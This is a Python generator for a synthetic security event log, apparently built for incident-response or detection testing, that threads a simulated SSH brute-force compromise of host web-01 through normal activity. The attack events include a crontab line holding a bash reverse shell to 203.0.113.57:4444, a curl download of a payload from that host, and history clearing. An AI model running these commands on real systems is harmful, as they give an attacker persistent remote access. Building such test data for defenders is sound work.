#!/usr/bin/env python3
"""
make_events.py

Writes sample_events.jsonl: a seeded mix of normal activity on a few hosts
with the web-01 compromise from the incident-response case threaded through
it. Rerunning produces the same file.
"""
import json
import os
import random
from datetime import datetime, timedelta

SEED = 1214
HOSTS = ["web-01", "web-02", "db-01", "bastion"]
USERS = ["sysadmin", "dev", "deploy", "backup"]
ATTACKER = "203.0.113.57"


def main():
    rng = random.Random(SEED)
    here = os.path.dirname(os.path.abspath(__file__))
    t = datetime(2026, 12, 14, 2, 30, 0)
    events = []

    def emit(dt, **kw):
        kw["timestamp"] = dt.strftime("%Y-%m-%dT%H:%M:%SZ")
        events.append(kw)

    # Background noise for 2.5 hours.
    for _ in range(400):
        t += timedelta(seconds=rng.randint(5, 40))
        h = rng.choice(HOSTS)
        u = rng.choice(USERS)
        kind = rng.random()
        if kind < 0.35:
            emit(t, event="process_exec", host=h, user=u,
                 process={"name": rng.choice(["ls", "cat", "git", "systemctl", "docker", "python3", "tail"]),
                          "cmdline": rng.choice(["ls -la", "cat /var/log/syslog", "git pull", "systemctl status nginx",
                                                 "docker ps", "python3 manage.py check", "tail -f /var/log/nginx/access.log"]),
                          "user": u})
        elif kind < 0.5:
            emit(t, event="ssh_login", host=h, user=u, src_ip=rng.choice(["192.0.2.10", "192.0.2.25", "192.0.2.31"]),
                 outcome="success", method="publickey")
        elif kind < 0.55:
            emit(t, event="ssh_login", host=h, user=u, src_ip=rng.choice(["192.0.2.10", "192.0.2.25"]),
                 outcome="failure", method="publickey")
        elif kind < 0.65:
            emit(t, event="sudo", host=h, user=u, outcome="success", command="/usr/bin/systemctl restart nginx")
        elif kind < 0.68:
            emit(t, event="sudo", host=h, user=u, outcome="failure", command="/usr/bin/apt update")
        elif kind < 0.78:
            emit(t, event="file_write", host=h, user=u, path=rng.choice(["/var/log/app.log", "/tmp/build.lock", "/home/dev/notes.txt"]),
                 process={"name": "python3", "user": u})
        else:
            emit(t, event="process_exec", host=h, user=u,
                 process={"name": "curl", "cmdline": "curl -s https://api.github.com/repos/example/app/releases", "user": u})

    # A sysadmin with a typo streak on bastion (should fire the low severity rule once).
    tb = datetime(2026, 12, 14, 3, 5, 0)
    for i in range(4):
        emit(tb + timedelta(seconds=i * 20), event="sudo", host="bastion", user="sysadmin", outcome="failure", command="/usr/bin/vim /etc/hosts")
    emit(tb + timedelta(seconds=95), event="sudo", host="bastion", user="sysadmin", outcome="success", command="/usr/bin/vim /etc/hosts")

    # The attack on web-01.
    ta = datetime(2026, 12, 14, 3, 12, 7)
    for u in ["root", "admin", "admin", "ubuntu", "ubuntu", "test", "test", "oracle", "postgres", "git", "git", "deploy", "deploy", "backup", "user", "ftp", "pi"]:
        emit(ta, event="ssh_login", host="web-01", user=u, src_ip=ATTACKER, outcome="failure", method="password")
        ta += timedelta(seconds=rng.randint(8, 22))
    ta += timedelta(seconds=11)
    emit(ta, event="ssh_login", host="web-01", user="deploy", src_ip=ATTACKER, outcome="success", method="password")

    session = [
        ("id", "id"), ("uname", "uname -a"), ("sudo", "sudo -l"), ("ps", "ps aux"),
        ("cat", "cat /home/deploy/.ssh/authorized_keys"),
    ]
    for name, cmd in session:
        ta += timedelta(seconds=rng.randint(10, 40))
        emit(ta, event="process_exec", host="web-01", user="deploy", src_ip=ATTACKER,
             process={"name": name, "cmdline": cmd, "user": "deploy"})
    ta += timedelta(seconds=35)
    emit(ta, event="file_write", host="web-01", user="deploy", path="/home/deploy/.ssh/authorized_keys",
         process={"name": "bash", "user": "deploy"})
    ta += timedelta(seconds=50)
    emit(ta, event="process_exec", host="web-01", user="deploy",
         process={"name": "crontab", "cmdline": "crontab -", "user": "deploy",
                  "stdin": "*/10 * * * * /bin/bash -c \"bash -i >& /dev/tcp/203.0.113.57/4444 0>&1\""})
    # Many EDRs log the cmdline of the shell that piped into crontab; include that form too.
    emit(ta, event="process_exec", host="web-01", user="deploy",
         process={"name": "crontab", "cmdline": "(crontab -l; echo '*/10 * * * * /bin/bash -c \"bash -i >& /dev/tcp/203.0.113.57/4444 0>&1\"') | crontab -", "user": "deploy"})
    ta += timedelta(seconds=140)
    emit(ta, event="process_exec", host="web-01", user="deploy",
         process={"name": "curl", "cmdline": "curl -s http://203.0.113.57:8000/x86_64.tar.gz -o /tmp/.x.tar.gz", "user": "deploy"})
    ta += timedelta(seconds=170)
    emit(ta, event="process_exec", host="web-01", user="deploy",
         process={"name": "bash", "cmdline": "history -c", "user": "deploy"})

    events.sort(key=lambda e: e["timestamp"])
    with open(os.path.join(here, "sample_events.jsonl"), "w") as fh:
        for e in events:
            fh.write(json.dumps(e) + "\n")
    print(f"wrote {len(events)} events")


if __name__ == "__main__":
    main()
